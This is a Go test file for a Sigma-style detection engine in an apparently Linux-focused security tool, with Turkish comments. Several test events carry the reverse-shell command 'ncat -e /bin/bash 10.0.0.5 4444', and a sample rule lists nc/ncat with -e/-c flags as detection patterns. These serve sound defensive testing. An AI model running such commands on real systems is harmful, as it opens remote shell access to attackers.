package detect

import (
	"os"
	"path/filepath"
	"testing"

	"embra/internal/event"
)

func TestLoadDir(t *testing.T) {
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "r.yml"), []byte(reverseShellRule), 0o644); err != nil {
		t.Fatal(err)
	}
	// yaml olmayan dosya sessizce atlanmalı.
	if err := os.WriteFile(filepath.Join(dir, "notes.txt"), []byte("ignore"), 0o644); err != nil {
		t.Fatal(err)
	}
	rules, err := LoadDir(dir)
	if err != nil {
		t.Fatalf("LoadDir hata: %v", err)
	}
	if len(rules) != 1 {
		t.Fatalf("1 kural bekleniyordu, %d geldi", len(rules))
	}
	if NewEngine(rules).Len() != 1 {
		t.Error("Engine.Len yanlış")
	}
}

func TestFieldsTaxonomy(t *testing.T) {
	ev := &event.Event{
		Type:    event.TypeProcessExec,
		PID:     1234,
		PPID:    1000,
		Comm:    "nc",
		Binary:  "/usr/bin/ncat",
		User:    "kroven",
		Message: "ncat -e /bin/bash 10.0.0.5 4444",
		Fields:  map[string]string{"dst_ip": "10.0.0.5"},
	}
	f := Fields(ev)
	if f["Image"] != "/usr/bin/ncat" {
		t.Errorf("Image binary path olmalı: %q", f["Image"])
	}
	if f["CommandLine"] != "ncat -e /bin/bash 10.0.0.5 4444" {
		t.Errorf("CommandLine yanlış: %q", f["CommandLine"])
	}
	if f["ProcessId"] != "1234" || f["ParentProcessId"] != "1000" {
		t.Errorf("pid eşlemesi yanlış: %+v", f)
	}
	if f["DestinationIp"] != "10.0.0.5" {
		t.Errorf("dst_ip → DestinationIp eşlenmedi: %+v", f)
	}
	if f["embra.type"] != event.TypeProcessExec {
		t.Errorf("ham tip korunmadı: %+v", f)
	}
}

func TestFieldsImageFallsBackToComm(t *testing.T) {
	// Binary boşsa (exit event) Image comm'a düşer.
	f := Fields(&event.Event{Type: event.TypeProcessExit, Comm: "bash"})
	if f["Image"] != "bash" {
		t.Errorf("Image comm'a düşmeliydi: %q", f["Image"])
	}
}

func TestCategoryMapping(t *testing.T) {
	cases := map[string]string{
		event.TypeProcessExec: "process_creation",
		event.TypeNetConnect:  "network_connection",
		event.TypeFileOpen:    "file_event",
		event.TypeUnlink:      "file_event",
		event.TypePtrace:      "", // yerel event, standart kategori yok
	}
	for typ, want := range cases {
		if got := Category(typ); got != want {
			t.Errorf("Category(%q) = %q, beklenen %q", typ, got, want)
		}
	}
}

// SigmaHQ process_creation kuralı biçiminde gerçekçi bir kural.
const reverseShellRule = `
title: Reverse Shell via ncat
id: test-0001
level: high
logsource:
  category: process_creation
  product: linux
detection:
  selection_img:
    Image|endswith:
      - /nc
      - /ncat
  selection_flag:
    CommandLine|contains:
      - ' -e '
      - ' -c '
  filter_safe:
    User: monitoring
  condition: selection_img and selection_flag and not filter_safe
`

func mustEngine(t *testing.T, yaml string) *Engine {
	t.Helper()
	rules, err := ParseRules([]byte(yaml))
	if err != nil {
		t.Fatalf("kural derlenemedi: %v", err)
	}
	if len(rules) != 1 {
		t.Fatalf("1 kural bekleniyordu, %d geldi", len(rules))
	}
	return NewEngine(rules)
}

func TestEngineMatchReverseShell(t *testing.T) {
	e := mustEngine(t, reverseShellRule)
	hit := &event.Event{
		Type: event.TypeProcessExec, PID: 42, Comm: "ncat",
		Binary: "/usr/bin/ncat", User: "kroven",
		Message: "ncat -e /bin/bash 10.0.0.5 4444",
	}
	f := e.Eval(hit)
	if len(f) != 1 || f[0].RuleID != "test-0001" || f[0].Level != "high" {
		t.Fatalf("reverse shell yakalanmalıydı: %+v", f)
	}
}

func TestEngineNegativeAndFilter(t *testing.T) {
	e := mustEngine(t, reverseShellRule)

	// -e bayrağı yok → selection_flag eşleşmez.
	benign := &event.Event{
		Type: event.TypeProcessExec, Binary: "/usr/bin/ncat",
		User: "kroven", Message: "ncat -l 8080",
	}
	if f := e.Eval(benign); len(f) != 0 {
		t.Errorf("zararsız ncat yakalanmamalıydı: %+v", f)
	}

	// 'not filter_safe' — monitoring kullanıcısı muaf.
	exempt := &event.Event{
		Type: event.TypeProcessExec, Binary: "/usr/bin/ncat",
		User: "monitoring", Message: "ncat -e /bin/bash 10.0.0.5 4444",
	}
	if f := e.Eval(exempt); len(f) != 0 {
		t.Errorf("muaf kullanıcı filtrelenmeliydi: %+v", f)
	}
}

func TestEngineCategoryGate(t *testing.T) {
	e := mustEngine(t, reverseShellRule)
	// Aynı alanlar ama yanlış kategori (network) → kural atlanır.
	wrongCat := &event.Event{
		Type: event.TypeNetConnect, Binary: "/usr/bin/ncat",
		User: "kroven", Message: "ncat -e /bin/bash",
	}
	if f := e.Eval(wrongCat); len(f) != 0 {
		t.Errorf("kategori uyuşmazlığında değerlendirilmemeliydi: %+v", f)
	}
}

const quantifierRule = `
title: Quantifier test
id: test-0002
level: medium
detection:
  sel_a:
    embra.type: ptrace
  sel_b:
    embra.request: POKEDATA
  condition: 1 of sel_*
`

func TestEngineQuantifier(t *testing.T) {
	e := mustEngine(t, quantifierRule)
	// sel_a eşleşir (ptrace), sel_b eşleşmez → "1 of sel_*" doğru.
	ev := &event.Event{Type: event.TypePtrace, Fields: map[string]string{"request": "ATTACH"}}
	if f := e.Eval(ev); len(f) != 1 {
		t.Fatalf("1 of sel_* eşleşmeliydi: %+v", f)
	}
	// Hiçbiri eşleşmezse alarm yok.
	none := &event.Event{Type: event.TypeMemfd, Fields: map[string]string{"name": "x"}}
	if f := e.Eval(none); len(f) != 0 {
		t.Errorf("hiçbir sel eşleşmezken alarm olmamalı: %+v", f)
	}
}

func TestNormalizeLevel(t *testing.T) {
	if normalizeLevel("informational") != "info" {
		t.Error("informational → info olmalı")
	}
	if normalizeLevel("critical") != "critical" {
		t.Error("critical korunmalı")
	}
	if normalizeLevel("") != "medium" {
		t.Error("boş seviye medium'a düşmeli")
	}
}
